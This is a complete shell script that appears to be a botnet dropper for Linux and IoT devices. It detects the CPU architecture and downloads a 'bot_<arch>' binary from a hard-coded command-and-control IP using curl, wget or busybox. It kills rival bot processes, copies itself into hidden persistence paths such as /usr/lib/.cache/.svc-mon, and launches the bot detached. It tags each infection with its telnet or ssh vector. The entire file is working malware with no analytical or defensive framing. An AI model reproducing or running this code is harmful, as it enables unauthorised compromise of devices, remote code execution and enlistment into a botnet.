#!/bin/sh
VARIANT="${1:-manual}"
ARCHS="mips mipsel mips64 mips64el x86 x86_64 aarch64 arm64 armv7l armv6l armv5l armv4l armv8l armeb aarch64_be i686 ppc ppc64 ppc64le s390x riscv64 riscv32 loongarch64 sh4 sparc sparc64 m68k arc x32"
CNC_IP="45.207.157.28"
trap '' HUP

case "$VARIANT" in
  telnet)
    tag=$(dd if=/dev/urandom bs=4 count=1 2>/dev/null | od -An -tx1 | tr -d ' \n')
    [ -n "$tag" ] && VARIANT="telnet:$tag"
    ;;
  telnet:*) ;;
  ssh)
    tag=$(dd if=/dev/urandom bs=4 count=1 2>/dev/null | od -An -tx1 | tr -d ' \n')
    [ -n "$tag" ] && VARIANT="ssh:$tag"
    ;;
  ssh:*) ;;
esac

detect_arch() {
    m=$(uname -m 2>/dev/null)
    case "$m" in
        x86_64|amd64) echo x86_64 ;;
        aarch64|arm64) echo aarch64 ;;
        i686|i386|i486|i586) echo i686 ;;
        armv8l|armv7l|armv7|arm) echo armv7l ;;
        armv6l) echo armv6l ;;
        armv5tel|armv5l) echo armv5l ;;
        armv4tl|armv4l) echo armv4l ;;
        mips) echo mips ;;
        mips64) echo mips64 ;;
        mips64el) echo mips64el ;;
        mipsel|mipsle) echo mipsel ;;
        ppc|powerpc) echo ppc ;;
        ppc64|powerpc64) echo ppc64 ;;
        ppc64le) echo ppc64le ;;
        s390x) echo s390x ;;
        riscv64) echo riscv64 ;;
        riscv32|riscv) echo riscv32 ;;
        loongarch64|loongarch) echo loongarch64 ;;
        armeb|armv7eb|armv5teb) echo armeb ;;
        aarch64_be) echo aarch64_be ;;
        sh4|sh4eb|sh3|sh3eb) echo sh4 ;;
        sparc) echo sparc ;;
        sparc64) echo sparc64 ;;
        m68k) echo m68k ;;
        arc) echo arc ;;
        *) return 1 ;;
    esac
}

SVC_LOCK="/usr/lib/.cache/.svc-lock"
PERSIST_PATHS="/usr/lib/.cache/.svc-mon /var/lib/.local/.svc-daemon /usr/lib/.config/.sys-cache /data/local/tmp/.svc-new /tmp/.svc-new /dev/shm/.svc-new /var/tmp/.svc-new"

safe_readlink() {
    readlink "$1" 2>/dev/null
}

kill_bots_by_exe() {
    for persist in $PERSIST_PATHS; do
        for exe_link in /proc/[0-9]*/exe; do
            [ -r "$exe_link" ] || continue
            pid=${exe_link#/proc/}; pid=${pid%/exe}
            exe=$(safe_readlink "$exe_link") || continue
            case "$exe" in *"(deleted)"*) exe=${exe%" (deleted)"} ;; esac
            [ "$exe" = "$persist" ] && kill -9 "$pid" 2>/dev/null
        done
    done
}

bot_running() {
    want="$1"
    if [ -n "$want" ]; then
        for exe_link in /proc/[0-9]*/exe; do
            [ -r "$exe_link" ] || continue
            exe=$(safe_readlink "$exe_link") || continue
            case "$exe" in *"(deleted)"*) exe=${exe%" (deleted)"} ;; esac
            [ "$exe" = "$want" ] && return 0
        done
        return 1
    fi
    for persist in $PERSIST_PATHS; do
        for exe_link in /proc/[0-9]*/exe; do
            [ -r "$exe_link" ] || continue
            exe=$(safe_readlink "$exe_link") || continue
            case "$exe" in *"(deleted)"*) exe=${exe%" (deleted)"} ;; esac
            [ "$exe" = "$persist" ] && return 0
        done
    done
    return 1
}

find_live_dir() {
    for exe_link in /proc/[0-9]*/exe; do
        [ -r "$exe_link" ] || continue
        exe=$(safe_readlink "$exe_link") || continue
        case "$exe" in *"(deleted)"*) exe=${exe%" (deleted)"} ;; esac
        base=${exe##*/}
        case "$base" in
            .k*|.svc-*|bot|bot_*|stress_agent)
                d=${exe%/*}
                [ -d "$d" ] && [ -w "$d" ] && { printf '%s\n' "$d"; return 0; }
                ;;
        esac
    done
    return 1
}

stop_existing_bots() {
    kill_bots_by_exe
    sleep 0.3
    kill_bots_by_exe
}

fetch_payload() {
    name="$1"
    out="$2"
    if command -v curl >/dev/null 2>&1; then
        curl -4 --connect-timeout 8 --max-time 30 -fsSL "http://$CNC_IP/$name" -o "$out" </dev/null 2>/dev/null && return 0
        curl -4 --connect-timeout 8 --max-time 30 -fsSk "https://$CNC_IP/$name" -o "$out" </dev/null 2>/dev/null && return 0
    fi
    if command -v wget >/dev/null 2>&1; then
        wget -4 -T 20 -q "http://$CNC_IP/$name" -O "$out" </dev/null 2>/dev/null && return 0
        wget -4 -T 20 --no-check-certificate -q "https://$CNC_IP/$name" -O "$out" </dev/null 2>/dev/null && return 0
    fi
    if command -v busybox >/dev/null 2>&1; then
        busybox wget -T 20 -q "http://$CNC_IP/$name" -O "$out" </dev/null 2>/dev/null && return 0
    fi
    return 1
}

start_bot() {
    dst="$1"
    echo "launching ..." >&2
    if command -v setsid >/dev/null 2>&1; then
        setsid "$dst" </dev/null >/dev/null 2>&1 &
    else
        nohup "$dst" </dev/null >/dev/null 2>&1 &
    fi
    disown 2>/dev/null || true
    sleep 2
    if bot_running "$dst"; then
        echo "process up" >&2
        return 0
    fi
    echo "process missing" >&2
    return 1
}

install_persist() {
    bin="$1"
    for persist in $PERSIST_PATHS; do
        mkdir -p "$(dirname "$persist")" 2>/dev/null
        if cp "$bin" "$persist" 2>/dev/null; then
            chmod 755 "$persist" 2>/dev/null
            if [ -s "$persist" ] && [ "$(dd if="$persist" bs=4 count=1 2>/dev/null)" = "$(printf '\177ELF')" ]; then
                printf '%s\n' "$persist"
                return 0
            fi
            rm -f "$persist" 2>/dev/null
        fi
    done
    return 1
}

x() {
    a="$1"
    b="b$$"
    dst=""
    echo "downloading $a ..." >&2
    for p in /tmp /var/run /dev/shm /mnt /root /; do
        cd "$p" 2>/dev/null || continue
        for name in "bot_$a"; do
            fetch_payload "$name" "$b" || true
            if [ -f "$b" ] && [ -s "$b" ] && [ "$(dd if="$b" bs=4 count=1 2>/dev/null)" = "$(printf '\177ELF')" ]; then
                chmod +x "$b"
                dst=""
                d=$(find_live_dir)
                if [ -n "$d" ]; then
                    t="$d/.svc-new"
                    if cp "$b" "$t" 2>/dev/null; then
                        chmod 755 "$t" 2>/dev/null
                        if [ -s "$t" ] && "$t" --selftest >/dev/null 2>&1; then
                            dst="$t"
                        else
                            rm -f "$t" 2>/dev/null
                        fi
                    fi
                fi
                if [ -z "$dst" ]; then
                    dst=$(install_persist "$b")
                    if [ -n "$dst" ]; then
                        if ! "$dst" --selftest >/dev/null 2>&1; then
                            rm -f "$dst" 2>/dev/null
                            dst=""
                        fi
                    fi
                fi
                if [ -n "$dst" ]; then
                    printf '%s\n' "$VARIANT" > "$(dirname "$dst")/.svc-var" 2>/dev/null
                    rm -f "$b"
                    echo "starting ..." >&2
                    start_bot "$dst" && return 0
                    echo "start failed" >&2
                    return 2
                fi
                rm -f "$b"
                echo "install failed" >&2
                return 1
            fi
            rm -f "$b"
        done
    done
    return 1
}

ok=0
da=$(detect_arch)
if [ -n "$da" ]; then
    x "$da"
    rc=$?
    if [ "$rc" -eq 0 ]; then
        ok=1
    elif [ "$rc" -eq 2 ]; then
        echo "install failed: bot did not stay running" >&2
        exit 1
    fi
fi
if [ "$ok" -eq 0 ]; then
    for arch in $ARCHS; do
        [ "$arch" = "$da" ] && continue
        x "$arch"
        rc=$?
        if [ "$rc" -eq 0 ]; then
            ok=1
            break
        elif [ "$rc" -eq 2 ]; then
            echo "install failed: bot did not stay running" >&2
            exit 1
        fi
    done
fi
if [ "$ok" -eq 0 ]; then
    echo "install failed: payload download or persist failed" >&2
    exit 1
fi
echo "installed" >&2
exit 0